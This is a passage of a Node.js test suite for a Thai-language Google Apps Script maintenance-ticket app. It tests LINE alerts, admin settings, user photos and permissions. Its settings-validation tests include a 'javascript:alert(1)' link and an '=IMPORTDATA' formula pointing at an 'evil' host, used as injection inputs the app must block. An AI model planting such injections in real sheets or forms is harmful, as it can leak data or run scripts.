  r = gas.apiBulkUpdate("tok", ["A1", "X9", "A2"], { priority: "ด่วน", due_reason: "  ลูกค้าขอเร่ง  " });
  assert.strictEqual(r.done, 2);
  assert.strictEqual(r.failed.length, 1);
  assert.ok(r.failed[0].indexOf("X9") === 0);
  assert.deepStrictEqual([calls[0].ctx.needDueReason, calls[0].ctx.dueReason], [true, "ลูกค้าขอเร่ง"], "ส่งเหตุผล (ตัดช่องว่าง) ลงจุดเขียน");
  assert.ok(!("due_reason" in calls[0].changes), "เหตุผลไม่ใช่ฟิลด์ของใบ ห้ามหลุดเข้า changes");
  calls = [];
  gas.apiBulkUpdate("tok", ["A1"], { assignee: "ช่างชล" });   // ไม่แตะกำหนด = ไม่ต้องมีเหตุผล
  assert.strictEqual(calls.length, 1);
}

/* ═══ เตือนช่าง: ของที่ส่งออกไปข้างนอกค้างคนละแบบ ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.Logger = { log: () => {} };
  gas.cfg_ = (k, d) => d;
  gas.ticketLink_ = () => "";
  gas.emailOf_ = (n) => n + "@test";

  const sent = [];
  gas.sendMail_ = (to, subj, body) => sent.push({ to, subj, body });

  const old = new Date(Date.now() - 10 * 864e5).toISOString();
  const soon = new Date(Date.now() + 5 * 864e5).toISOString();
  const past = new Date(Date.now() - 1 * 864e5).toISOString();

  gas.rowsToObjects_ = () => [
    { ticket_id: "O1", machine_name: "Cut", assignee: "ช่างชล", created_at: old,
      status: "ส่งซ่อมภายนอก", expect_back: soon },
    { ticket_id: "O2", machine_name: "Die", assignee: "ช่างชล", created_at: old,
      status: "ส่งซ่อมภายนอก", expect_back: past },
    { ticket_id: "O3", machine_name: "Saw", assignee: "ช่างชล", created_at: old,
      status: "ส่งซ่อมภายนอก", expect_back: "" },
  ];
  gas.nudgeAssignees();
  assert.strictEqual(sent.length, 1);
  const body = sent[0].body;
  assert.ok(body.indexOf("O1") === -1, "ยังไม่ถึงกำหนดรับคืน = รออยู่ตามปกติ ไม่ใช่งานค้าง");
  assert.ok(body.indexOf("O2") > -1, "เลยกำหนดรับคืนแล้วต้องเตือนให้ตามของ");
  assert.ok(body.indexOf("O3") > -1, "ไม่ได้ใส่กำหนดไว้ = ไม่มีใครถือกำหนดอยู่เลย ต้องเตือน");
}

/* ═══ แจ้งเตือน LINE: เฉพาะใบวิกฤต/ด่วน · ปิดเป็นค่าเริ่มต้น · ล้มเหลวต้องไม่ทำให้ใบพัง · ไม่รั่วโทเคน ═══ */
{
  const mk = (cfg, props, fetchImpl) => {
    const g = {}, calls = [], logs = [];
    vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
    g.Logger = { log: (m) => logs.push(m) };
    g.cfg_ = (k, d) => (k in cfg ? cfg[k] : d);
    g.ticketLink_ = () => "https://x/exec";
    g.thDate_ = () => "22/10/2569";
    g.sendMail_ = () => {};
    g.PropertiesService = { getScriptProperties: () => ({ getProperty: (k) => (k in props ? props[k] : null) }) };
    g.UrlFetchApp = { fetch: (url, o) => { calls.push({ url, o }); return fetchImpl(url, o); } };
    return { g, calls, logs };
  };
  const ok = () => ({ getResponseCode: () => 200, getContentText: () => "{}" });
  const P = { LINE_TOKEN: "SECRET-TOKEN", LINE_TO: "Cgroup1" };
  const ON = { "เปิดแจ้งเตือน LINE": "ใช่" };
  const tk = (priority, extra) => Object.assign({ ticket_id: "R-1", priority, machine_name: "Extruder 1", description: "มอเตอร์   ร้อน\nมีกลิ่นไหม้", reporter: "สมชาย", department: "ผลิต", due_at: "x", cost: 99999, machine_down: "หยุดเดิน" }, extra);

  // ปิดอยู่ (ค่าเริ่มต้น) → ไม่ยิงเลย แม้เป็นใบวิกฤต
  let m = mk({}, P, ok);
  m.g.notifyNewTicket_(tk("วิกฤต"));
  assert.strictEqual(m.calls.length, 0, "ค่าเริ่มต้นต้องปิด LINE");

  // เปิด: วิกฤต/ด่วนส่ง · ปกติ/ไม่เร่งด่วนไม่ส่ง
  m = mk(ON, P, ok);
  ["วิกฤต", "ด่วน", "ปกติ", "ไม่เร่งด่วน"].forEach((p) => m.g.notifyNewTicket_(tk(p)));
  assert.strictEqual(m.calls.length, 2, "ส่งเฉพาะวิกฤตกับด่วน");
  const c0 = m.calls[0], body = JSON.parse(c0.o.payload);
  assert.strictEqual(c0.url, "https://api.line.me/v2/bot/message/push");
  assert.strictEqual(c0.o.headers.Authorization, "Bearer SECRET-TOKEN");
  assert.strictEqual(body.to, "Cgroup1");
  const txt = body.messages[0].text;
  assert.strictEqual(txt.split("\n")[0], "🚨 งานซ่อมวิกฤต R-1 · Extruder 1", "บรรทัดแรก (ที่โชว์ในแจ้งเตือน) ต้องมีระดับ เลขใบ เครื่อง");
  assert.ok(txt.includes("🔧 อาการ: มอเตอร์ ร้อน มีกลิ่นไหม้") && txt.includes("👤 ผู้แจ้ง: สมชาย (ผลิต)") && txt.includes("⏰ ปิดภายใน: 22/10/2569") && txt.includes("🔗 https://x/exec"), "ต้องมีอาการ (ยุบช่องว่าง) ผู้แจ้ง กำหนดปิด ลิงก์ พร้อมอีโมจิกำกับ");
  assert.ok(txt.includes("🛑 เครื่องหยุดเดิน") && !txt.includes("เดินต่อได้"), "บอกว่าเครื่องหยุดเมื่อใบระบุหยุดเดิน");
  const ctn = mk(ON, P, ok); ctn.g.notifyNewTicket_(tk("ด่วน", { machine_down: "เดินต่อได้" }));
  assert.ok(JSON.parse(ctn.calls[0].o.payload).messages[0].text.includes("▶️ เครื่องเดินต่อได้"), "เดินต่อได้ต้องบอกเช่นกัน");
  const nom = mk(ON, P, ok); nom.g.notifyNewTicket_(tk("ด่วน", { machine_name: "", machine_down: "" }));
  const nomTxt = JSON.parse(nom.calls[0].o.payload).messages[0].text;
  assert.strictEqual(nomTxt.split("\n")[0], "⚠️ งานซ่อมด่วน R-1", "งานไม่มีเครื่อง บรรทัดแรกไม่ต้องมีจุดกลาง");
  assert.ok(!/หยุดเดิน|เดินต่อได้/.test(nomTxt), "ใบไม่มีสถานะเครื่อง ไม่ต้องใส่บรรทัดสถานะ");
  assert.ok(JSON.parse(m.calls[1].o.payload).messages[0].text.startsWith("⚠️ งานซ่อมด่วน"), "ด่วนใช้ไอคอน ⚠️");
  assert.ok(!txt.includes("99999"), "ไม่ส่งค่าใช้จ่ายเข้ากลุ่ม");
  const long = mk(ON, P, ok);
  long.g.notifyNewTicket_(tk("ด่วน", { description: "ก".repeat(400) }));
  assert.ok(JSON.parse(long.calls[0].o.payload).messages[0].text.includes("ก".repeat(150) + "…"), "อาการยาวต้องตัดที่ 150 ตัวอักษร");

  // ไม่ได้ตั้งโทเคน/ปลายทาง → ไม่ยิง ไม่ throw
  m = mk(ON, {}, ok);
  assert.doesNotThrow(() => m.g.notifyNewTicket_(tk("วิกฤต")));
  assert.strictEqual(m.calls.length, 0);

  // LINE ตอบ 429 / เน็ตหลุด → ไม่ throw, log ไม่มีโทเคน
  m = mk(ON, P, () => ({ getResponseCode: () => 429, getContentText: () => '{"message":"limit"}' }));
  assert.doesNotThrow(() => m.g.notifyNewTicket_(tk("วิกฤต")));
  assert.ok(m.logs.some((x) => x.includes("429")), "ต้อง log รหัสตอบกลับ");
  m = mk(ON, P, () => { throw new Error("เน็ตหลุด"); });
  assert.doesNotThrow(() => m.g.notifyNewTicket_(tk("วิกฤต")));
  assert.ok(!m.logs.concat([m.g.linePush_("x")]).join("|").includes("SECRET-TOKEN"), "โทเคนต้องไม่โผล่ใน log/ผลลัพธ์");

  // testLine ส่งได้แม้สวิตช์ปิด (ใช้ทดสอบก่อนเปิดจริง) แต่ต้องเป็นเจ้าของ
  m = mk({}, P, ok);
  m.g.Session = { getActiveUser: () => ({ getEmail: () => "owner@x" }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) };
  assert.strictEqual(m.g.testLine(), "ส่ง LINE สำเร็จ");
  assert.strictEqual(m.calls.length, 1);
  m.g.Session = { getActiveUser: () => ({ getEmail: () => "x@x" }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) };
  assert.throws(() => m.g.testLine(), /เฉพาะเจ้าของสคริปต์/);

  // ค่าตั้งต้นในชีต + ไม่มีโทเคนฝังในโค้ด
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  assert.ok(/\['เปิดแจ้งเตือน LINE', 'ไม่'/.test(src), "แถวตั้งค่า LINE ค่าเริ่มต้นต้องเป็น ไม่");
  assert.ok(!/Bearer [A-Za-z0-9+\/=]{20,}/.test(src), "ห้ามมีโทเคนฝังในโค้ด");
}

/* ═══ หน้าตั้งค่าระบบ (แอดมินเท่านั้น): สิทธิ์ · ตรวจค่าที่ server · ทั้งก้อนหรือไม่เลย · Audit · ไม่รั่วรหัสลับ ═══ */
{
  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  // ทุกฟังก์ชันของหน้านี้ต้องขอ token ระดับ ADMIN เป็นบรรทัดแรก (TV/หัวหน้า/ช่างผ่านไม่ได้)
  ["apiAdminGetSettings(token)", "apiAdminSaveSettings(token, changes)", "apiAdminLineTest(token)"].forEach((sig) =>
    assert.ok(new RegExp("function " + sig.replace(/[()]/g, "\\$&") + " \\{\\s*(var user = )?requireAuth_\\(token, 'ADMIN'\\)").test(code), sig + " ต้องเริ่มด้วย requireAuth_(token, 'ADMIN')"));

  const mkSheet = (rows) => {
    const data = [["ชื่อค่า", "ค่า", "คำอธิบาย"], ...rows.map((r) => r.slice())], fmts = {};
    return { data, fmts, getLastRow: () => data.length,
      getRange: (r, c, nr, nc) => ({
        getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => { const o = row.slice(c - 1, c - 1 + (nc || 1)); while (o.length < (nc || 1)) o.push(""); return o; }),
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setNumberFormat(f) { fmts[r + "," + c] = f; return this; },
        setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; }
      }) };
  };
  const mk = (rows, role) => {
    const g = {}; vm.runInNewContext(code, g);
    const sh = mkSheet(rows), audits = [], asked = [], props = { LINE_TOKEN: "SECRET-TOKEN-VALUE", LINE_TO: "Cgroup-secret" }, cacheStore = {};
    g.sheet_ = () => sh;
    g.requireAuth_ = (tk, min) => { asked.push(min); if (tk === "tv") throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว"); if (tk !== "admin") throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return { name: "ผู้ดูแล", role: "ADMIN" }; };
    g.writeAudit_ = (a, tkt, d, who) => audits.push({ a, tkt, d, who });
    g.clearCache = () => { g.cleared = (g.cleared || 0) + 1; };
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    g.PropertiesService = { getScriptProperties: () => ({ getProperty: (k) => props[k] || null }) };
    g.CacheService = { getScriptCache: () => ({ get: (k) => cacheStore[k] || null, put: (k, v) => { cacheStore[k] = v; } }) };
    g.Logger = { log() {} };
    return { g, sh, audits, asked, props };
  };
  const J = (o) => JSON.parse(JSON.stringify(o));
  const base = () => [
    ["SLA ด่วน", 24, "ปิดงานภายในกี่ชั่วโมง"],
    ["อีเมลช่าง", "", "ผู้รับแจ้งเตือน"],
    ["QR เลี้ยงเบียร์ช่าง", "0812345678", "พร้อมเพย์"],
    ["เวลาเริ่มกะเช้า", new Date(1899, 11, 30, 7, 30), "HH:mm"],
    ["LINE_TOKEN", "AAAA-ลับ", "ไม่ควรอยู่ในชีต"],
    ["ค่าที่ผู้ใช้เพิ่มเอง", 5, "ไม่มีในค่าเริ่มต้น"],
    ["SLA ด่วน", 36, "แถวซ้ำ — แถวหลังชนะ (เหมือน cfg_)"]
  ];

  // สิทธิ์: ไม่ใช่ ADMIN ไม่ได้ (TV ถูกปฏิเสธก่อนแตะชีต)
  let m = mk(base());
  m.g.Utilities = { formatDate: () => "07:30" };
  ["tv", "lead"].forEach((tk) => ["apiAdminGetSettings", "apiAdminSaveSettings", "apiAdminLineTest"].forEach((fn) =>
    assert.throws(() => m.g[fn](tk, [{ key: "SLA ด่วน", value: 1 }]), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/, fn + " / " + tk)));
  assert.strictEqual(m.sh.data.length, 8, "คนไม่มีสิทธิ์ไม่แตะชีต");

  // อ่าน: แถวซ้ำ = แถวหลังชนะ · ค่าที่ระบบรู้จักแต่ไม่มีแถวถูกเติมให้ · รหัสลับถูกล็อกและไม่ส่งค่า · ไม่มี Date หลุดออก
  const out = J(m.g.apiAdminGetSettings("admin"));
  const get = (k) => out.items.find((x) => x.key === k);
  assert.strictEqual(get("SLA ด่วน").value, 36);
  assert.strictEqual(out.items.filter((x) => x.key === "SLA ด่วน").length, 1, "ชื่อซ้ำแสดงครั้งเดียว");
  assert.strictEqual(get("SLA ด่วน").kind, "num");
  assert.deepStrictEqual([get("SLA ด่วน").min, get("SLA ด่วน").max], [1, 8760]);
  assert.strictEqual(get("เวลาเริ่มกะเช้า").value, "07:30", "ค่าเวลาที่ Sheets แปลงเป็น Date ต้องกลับเป็นข้อความ HH:mm");
  assert.strictEqual(get("เวลาเริ่มกะเช้า").kind, "time");
  assert.strictEqual(get("ค่าที่ผู้ใช้เพิ่มเอง").kind, "num");
  assert.strictEqual(get("ค่าที่ผู้ใช้เพิ่มเอง").missing, false);
  const line = get("เปิดแจ้งเตือน LINE");
  assert.ok(line && line.missing === true && line.value === "ไม่" && line.kind === "yn", "แถวสวิตช์ LINE ที่ชีตเดิมยังไม่มี ต้องโผล่ให้แก้ได้");
  assert.ok(get("LINE_TOKEN").locked && get("LINE_TOKEN").value === "", "ชื่อที่เป็นรหัสลับต้องล็อกและไม่ส่งค่า");
  const blob = JSON.stringify(out);
  assert.ok(!blob.includes("SECRET-TOKEN-VALUE") && !blob.includes("Cgroup-secret") && !blob.includes("AAAA-ลับ"), "ห้ามมีค่ารหัสลับในผลที่ส่งออกหน้าเว็บ");
  assert.deepStrictEqual(out.line, { token: true, to: true, on: false }, "สถานะ LINE บอกแค่ตั้งแล้วหรือยัง");
  assert.ok(!("row" in out.items[0]), "เลขแถวภายในไม่ส่งออก");

  // ตรวจค่า: ผิดข้อเดียว ไม่เขียนอะไรเลย (ทั้งก้อน)
  const snap = JSON.stringify(m.sh.data);
  const bad = [
    [{ key: "SLA ด่วน", value: "abc" }, /ต้องเป็นตัวเลข/], [{ key: "SLA ด่วน", value: 0 }, /ระหว่าง 1 ถึง 8760/], [{ key: "SLA ด่วน", value: 99999 }, /ระหว่าง/],
    [{ key: "SLA ด่วน", value: -5 }, /ต้องเป็นตัวเลข/], [{ key: "เปิดแจ้งเตือน LINE", value: "yes" }, /"ใช่" หรือ "ไม่"/],
    [{ key: "เวลาเริ่มกะเช้า", value: "25:00" }, /HH:mm/], [{ key: "อีเมลช่าง", value: "a@x.com, ผิด" }, /ไม่ถูกต้อง/],
    [{ key: "ลิงก์ฟอร์มเช็คชีต", value: "http://x.com" }, /https/], [{ key: "ลิงก์ฟอร์มเช็คชีต", value: "javascript:alert(1)" }, /https/],
    [{ key: "LINE_TOKEN", value: "x" }, /รหัสลับ/], [{ key: "ไม่มีค่านี้", value: "x" }, /ไม่รู้จัก/], [{ key: "SLA ด่วน", value: "x".repeat(10) }, /ตัวเลข/]
  ];
  bad.forEach(([ch, re]) => assert.throws(() => m.g.apiAdminSaveSettings("admin", [{ key: "ชื่อบริษัท", value: "บริษัททดสอบ" }, ch]), re, JSON.stringify(ch)));
  assert.strictEqual(JSON.stringify(m.sh.data), snap, "รายการที่ผิดทำให้ทั้งก้อนถูกปฏิเสธ — ชีตต้องไม่ขยับ");
  assert.strictEqual(m.audits.length, 0);
  assert.throws(() => m.g.apiAdminSaveSettings("admin", []), /ไม่มีรายการ/);
  assert.throws(() => m.g.apiAdminSaveSettings("admin", [{ key: "SLA ด่วน", value: 5 }, { key: "SLA ด่วน", value: 6 }]), /ซ้ำ/);
  assert.throws(() => m.g.apiAdminSaveSettings("admin", Array.from({ length: 61 }, () => ({ key: "SLA ด่วน", value: 5 }))), /ไม่เกิน 60/);

  // บันทึกจริง: แก้แถวเดิม (แถวหลังของชื่อซ้ำ) · เติมแถวที่ยังไม่มี · อีเมลจัดรูปแบบ · เบอร์โทรเป็นข้อความ · Audit · ล้างแคช
  const r = J(m.g.apiAdminSaveSettings("admin", [
    { key: "SLA ด่วน", value: "48" },
    { key: "เปิดแจ้งเตือน LINE", value: "ใช่" },
    { key: "อีเมลช่าง", value: " a@x.com ,b@y.co.th " },
    { key: "QR เลี้ยงเบียร์ช่าง", value: "0899999999" },
    { key: "เวลาเริ่มกะเช้า", value: "08:00" },
    { key: "ค่าที่ผู้ใช้เพิ่มเอง", value: 5 }                 // ค่าเท่าเดิม = ไม่นับ ไม่เขียน
  ]));
  assert.strictEqual(r.saved, 5);
  assert.strictEqual(m.sh.data[7][1], 48, "ชื่อซ้ำ: เขียนแถวที่ cfg_ อ่านจริง (แถวหลังสุด)");
  assert.strictEqual(m.sh.data[1][1], 24, "แถวแรกของชื่อซ้ำไม่ถูกแตะ");
  const lineRow = m.sh.data.find((x) => x[0] === "เปิดแจ้งเตือน LINE");
  assert.ok(lineRow && lineRow[1] === "ใช่" && /LINE_TOKEN/.test(lineRow[2]), "เติมแถวใหม่พร้อมคำอธิบายเดิม");
  assert.strictEqual(m.sh.data[2][1], "a@x.com,b@y.co.th");
  assert.strictEqual(m.sh.data[3][1], "0899999999");
  assert.strictEqual(m.sh.fmts["4,2"], "@", "เบอร์โทรต้องถูกตั้งเป็นข้อความก่อนเขียน ไม่งั้น 08… เสียเลขศูนย์");
  assert.strictEqual(m.sh.fmts["5,2"], "@", "เวลา HH:mm ตั้งเป็นข้อความ ไม่ให้ Sheets แปลงเป็นเวลา");
  assert.strictEqual(m.g.cleared, 1, "ล้างแคชหลังบันทึก");
  assert.strictEqual(m.audits.length, 1);
  assert.strictEqual(m.audits[0].a, "แก้ตั้งค่าระบบ");
  assert.strictEqual(m.audits[0].who, "ผู้ดูแล");
  assert.deepStrictEqual(J(m.audits[0].d.map((d) => d.field)).sort(), ["SLA ด่วน", "QR เลี้ยงเบียร์ช่าง", "อีเมลช่าง", "เปิดแจ้งเตือน LINE", "เวลาเริ่มกะเช้า"].sort());
  assert.deepStrictEqual(J(m.audits[0].d.find((d) => d.field === "SLA ด่วน")), { field: "SLA ด่วน", oldValue: 36, newValue: 48 });
  assert.strictEqual(r.items.find((x) => x.key === "เปิดแจ้งเตือน LINE").missing, false, "ผลที่ส่งกลับเป็นค่าสด");

  // ไม่มีอะไรเปลี่ยน = ไม่เขียน ไม่ล้างแคช ไม่ลง Audit
  const again = J(m.g.apiAdminSaveSettings("admin", [{ key: "SLA ด่วน", value: 48 }]));
  assert.strictEqual(again.saved, 0);
  assert.strictEqual(m.audits.length, 1);
  assert.strictEqual(m.g.cleared, 1);

  // กันสูตรหลุดลงชีต
  m.g.apiAdminSaveSettings("admin", [{ key: "อีเมลช่าง", value: "" }, { key: "QR เลี้ยงเบียร์ช่าง", value: "=IMPORTDATA(\"https://evil/\")" }]);
  assert.strictEqual(m.sh.data[3][1][0], "'", "ค่าที่ขึ้นต้นด้วย = ต้องถูกกันไม่ให้เป็นสูตร");

  // ทดสอบ LINE: ส่งได้ · กดซ้ำภายใน 30 วิถูกกัน · TV/คนอื่นไม่ถึงขั้นส่ง
  m = mk(base());
  const sent = [];
  m.g.UrlFetchApp = { fetch: (u, o) => { sent.push(JSON.parse(o.payload).messages[0].text); return { getResponseCode: () => 200, getContentText: () => "{}" }; } };
  m.g.cfg_ = (k, d) => d;
  const t1 = J(m.g.apiAdminLineTest("admin"));
  assert.deepStrictEqual(t1, { ok: true, msg: "ส่ง LINE สำเร็จ" });
  assert.ok(sent[0].includes("ผู้ดูแล") && sent[0].includes("ทดสอบ"), "ข้อความทดสอบบอกว่าใครกด");
  assert.throws(() => m.g.apiAdminLineTest("admin"), /รอ 30 วินาที/);
  assert.strictEqual(sent.length, 1, "กดซ้ำต้องไม่ยิง LINE อีก");
  m = mk(base()); m.g.UrlFetchApp = { fetch: () => { throw new Error("ห้ามยิง"); } };
  assert.throws(() => m.g.apiAdminLineTest("tv"), /ดูข้อมูลได้อย่างเดียว/);
  m.props.LINE_TOKEN = ""; m.g.cfg_ = (k, d) => d;
  assert.strictEqual(J(m.g.apiAdminLineTest("admin")).ok, false, "ยังไม่ตั้งโทเคน = ok:false พร้อมข้อความบอกสาเหตุ");

  // setup() ใช้ค่าเริ่มต้นชุดเดียวกับหน้าตั้งค่า
  assert.ok(/ensure_\(SHEET_CONFIG, CFG_HEAD, configDefaults_\(\)\)/.test(code), "setup ต้องใช้ configDefaults_() ตัวเดียวกัน");
  const dg = {}; vm.runInNewContext(code, dg);
  const defs = dg.configDefaults_();
  assert.ok(defs.length > 25 && defs.every((x) => x.length === 3 && typeof x[0] === "string" && x[0].trim() === x[0]) && new Set(defs.map((x) => x[0])).size === defs.length, "ค่าเริ่มต้นต้องมีชื่อไม่ซ้ำและครบ 3 ช่อง");

  // หน้าเว็บ: เมนูซ่อมเป็นค่าเริ่มต้น · ต้องล็อกอิน · เปิดแท็บแล้วโหลด · ทีวีไม่เห็น · ไม่มีช่องรับรหัสลับ
  assert.ok(/class="tab-btn hidden" id="navAdmin" data-tab="admin"/.test(idx) && /id="tab-admin" class="tab-panel hidden/.test(idx), "เมนู/แผงตั้งค่าระบบ ซ่อมเป็นค่าเริ่มต้น");
  assert.ok(/NEED_LOGIN = \[[^\]]*"admin"/.test(app) && /admin: \["ตั้งค่าระบบ"/.test(app));
  assert.ok(app.includes('if (name === "admin") openAdminTab();'));
  assert.ok(/const isAdminUser = \(\) => isMgr\(\) && !TV_URL;/.test(app) && /const isMgr = \(\) => !!ME && \(RANK_OF\[ME\.role\] \|\| 0\) >= 3;/.test(app), "เมนูโผล่เฉพาะระดับ 3 (ADMIN/GM/DGM/DM) และไม่ใช่โหมดทีวี");
  assert.ok(/ADM\.data = null; ADM\.users = null; ADM\.edit = null; ADM\.mach = null; ADM\.medit = null; ADM\.mimp = null; ADM\.mscope = null; adminNav\(\);/.test(app) && /loadSeen\(\);\s*adminNav\(\);/.test(app), "เปลี่ยนคน/กู้ตัวตนแล้วต้องคำนวณเมนูใหม่");
  assert.ok(/initTv\(\);\s*initAdmin\(\);/.test(app), "ต้องผูกอีเวนต์ของหน้าตั้งค่าตอนเปิดหน้า");
  const adminJs = app.slice(app.indexOf("const ADM = "), app.indexOf("async function rdAccess()"));
  assert.ok(!/type="password"/.test(adminJs) && !/LINE_TOKEN["'`]\s*,/.test(adminJs), "หน้านี้ไม่รับรหัสลับ");
  assert.ok(!/(^|[^:])\/\/[^\n]*\bfetch|\bhttp:\/\//.test(adminJs.replace(/\/\*[\s\S]*?\*\//g, "")), "ไม่มีสแลชคู่ในโค้ดที่ HtmlService จะตัดทิ้ง");
}

/* ═══ รูปโปรไฟล์พนักงาน: อัปโหลดเอง/แอดมินแทน · เก็บไฟล์ใน Drive แบบไม่แชร์ · อ่านเป็น data URI · TV ไม่เห็น ═══ */
{
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  const HEAD = ["อีเมล", "ชื่อ-นามสกุล", "บทบาท", "ใช้งาน", "PIN", "SALT", "FAILED", "LOCKED", "รูป", "ชื่อเดิมที่เคยใช้", "สถานีประจำ", "สิทธิ์เสริม"];
  const mk = () => {
    const g = {}; vm.runInNewContext(code, g);
    const data = [HEAD.slice(),
      ["a@x.com", "ช่างเอ", "TECH", "ใช่", "", "", 0, "", "", "", "", ""],
      ["b@x.com", "ช่างบี", "TECH", "ใช่", "", "", 0, "", "", "", "", ""],
      ["c@x.com", "ช่างซี", "TECH", "ไม่", "", "", 0, "", "", "", "", ""]];
    const sh = { getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      getRange: (r, c) => ({ setValue(v) { data[r - 1][c - 1] = v; } }) };
    const files = {}, created = [], trashed = [], audits = [];
    let n = 0;
    g.sheet_ = () => sh;
    g.readSheet_ = () => data.slice(1).map((r) => Object.fromEntries(HEAD.map((h, i) => [h, r[i]])));
    g.DriveApp = {
      getFoldersByName: () => ({ hasNext: () => true, next: () => ({ createFile: (blob) => { const id = "FILEID" + (++n) + "x".repeat(24); const f = { id, name: blob.name, type: blob.type, bytes: blob.bytes };
          files[id] = f; created.push(f); return { getUrl: () => "https://drive.google.com/file/d/" + id + "/view" }; } }) }),
      createFolder: () => { throw new Error("ต้องใช้โฟลเดอร์เดิมที่มีอยู่"); },
      getFileById: (id) => { const f = files[id]; if (!f) throw new Error("no file"); return { getName: () => f.name, setTrashed: () => trashed.push(id),
        getBlob: () => ({ getContentType: () => f.type, getBytes: () => f.bytes }) }; }
    };
    g.Utilities = { newBlob: (bytes, type, name) => ({ bytes, type, name }), base64Decode: (s) => Buffer.from(s, "base64"),
      base64Encode: (b) => Buffer.from(b).toString("base64"), getUuid: () => "u" };
    g.SpreadsheetApp = { flush() {} };
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    g.CacheService = { getScriptCache: () => ({ get: () => null, put: () => {} }) };
    g.writeAudit_ = (a, t, d, who) => audits.push({ a, d: JSON.parse(JSON.stringify(d)), who });
    g.requireAuth_ = (tk) => {
      if (tk === "tv") throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว");
      if (tk === "admin") return { email: "admin@x.com", name: "แอดมิน", role: "ADMIN" };
      return { email: tk + "@x.com", name: "ช่าง" + tk, role: "TECH" };
    };
    return { g, data, files, created, trashed, audits };
  };
  const JPG = "data:image/jpeg;base64," + Buffer.from("fakejpeg").toString("base64");
  const m = mk();

  // ตัวเอง: email ว่าง = ของตัวเอง · ไฟล์ลง Drive ไม่แชร์ · ช่อง "รูป" เก็บลิงก์ · ลง Audit
  assert.strictEqual(m.g.apiSetUserPhoto("a", "", JPG).name, "ช่างเอ");
  assert.ok(/^https:\/\/drive\.google\.com\/file\/d\/FILEID1/.test(m.data[1][8]), "ช่อง รูป เก็บลิงก์ไฟล์");
  assert.ok(m.created[0].name.startsWith("user-a@x.com-") && m.created[0].type === "image/jpeg");
  assert.strictEqual(m.audits.length, 1);
  assert.ok(!/setSharing/.test(code.slice(code.indexOf("function apiSetUserPhoto"), code.indexOf("function apiUserPhotos"))), "ห้ามเปิดแชร์ไฟล์รูปพนักงาน");

  // เปลี่ยนซ้ำ: ไฟล์เก่าที่ระบบสร้าง (ชื่อ user-) ลงถังขยะ
  m.g.apiSetUserPhoto("a", "a@x.com", JPG);
  assert.deepStrictEqual(m.trashed, [m.created[0].id], "รูปเก่าที่ระบบสร้างเอง ย้ายลงถังขยะ");
  // ลิงก์ที่คนวางเอง (ชื่อไฟล์ไม่ใช่ user-) ไม่แตะ
  m.files["OWNFILE" + "y".repeat(25)] = { id: "OWNFILE" + "y".repeat(25), name: "selfie.jpg", type: "image/jpeg", bytes: Buffer.from("x") };
  m.data[2][8] = "https://drive.google.com/file/d/OWNFILE" + "y".repeat(25) + "/view";
  m.g.apiSetUserPhoto("admin", "b@x.com", JPG);
  assert.strictEqual(m.trashed.length, 1, "ไฟล์ที่คนอื่นวางลิงก์ไว้ห้ามลบ");

  // สิทธิ์: คนอื่นเปลี่ยนรูปของคนอื่นไม่ได้ · ADMIN ทำแทนได้ · TV ไม่ได้
  assert.throws(() => m.g.apiSetUserPhoto("a", "b@x.com", JPG), /เฉพาะรูปของตัวเอง/);
  assert.throws(() => m.g.apiSetUserPhoto("tv", "", JPG), /TV/);
  assert.throws(() => m.g.apiSetUserPhoto("admin", "ghost@x.com", JPG), /ไม่พบผู้ใช้/);
  // ไฟล์ผิดชนิด/ใหญ่เกิน ไม่เขียนอะไร
  const before = JSON.stringify(m.data), nCreated = m.created.length;
  assert.throws(() => m.g.apiSetUserPhoto("a", "", "data:image/svg+xml;base64,AAAA"), /PNG \/ JPG \/ WEBP/);
  assert.throws(() => m.g.apiSetUserPhoto("a", "", "data:text/html;base64,AAAA"), /PNG/);
  assert.throws(() => m.g.apiSetUserPhoto("a", "", "data:image/jpeg;base64," + "A".repeat(Math.ceil(m.g.USER_PHOTO_MAX / 0.75) + 8)), /รูปใหญ่เกิน/);
  assert.strictEqual(JSON.stringify(m.data), before); assert.strictEqual(m.created.length, nCreated);

  // อ่าน: ต้องล็อกอิน · TV ไม่ได้ · เฉพาะบัญชีที่ใช้งาน · ไฟล์ที่เปิดไม่ได้ข้าม ไม่ล้มทั้งรายการ
  const ph = m.g.apiUserPhotos("a").photos;
  assert.ok(ph["ช่างเอ"].startsWith("data:image/jpeg;base64,"), "คืนเป็น data URI");
  assert.ok(!("ช่างซี" in ph), "บัญชีที่ปิดใช้งานไม่ต้องส่งรูป");
  assert.ok(!("ช่างบี" in ph) || ph["ช่างบี"], "ไฟล์ของบีเป็นลิงก์ที่มีอยู่จริง");
  assert.throws(() => m.g.apiUserPhotos("tv"), /TV/, "รูปพนักงานไม่ขึ้นทีวี");
  m.data[2][8] = "https://drive.google.com/file/d/GONE" + "z".repeat(25) + "/view";
  assert.ok(!("ช่างบี" in m.g.apiUserPhotos("a").photos), "ไฟล์หาย = ข้าม (ใช้อักษรย่อแทน)");
  assert.ok(!/photoUrl_/.test(code), "ไม่ส่งลิงก์รูปไปกับ token ตอนล็อกอินอีก");
}

/* ═══ ผู้ใช้และสิทธิ์ (แอดมินเท่านั้น): กันล็อกตัวเอง · ไม่แตะ PIN · ชื่อเดิมเป็น alias · เพิ่ม/แก้/ปิด · Audit ═══ */
{
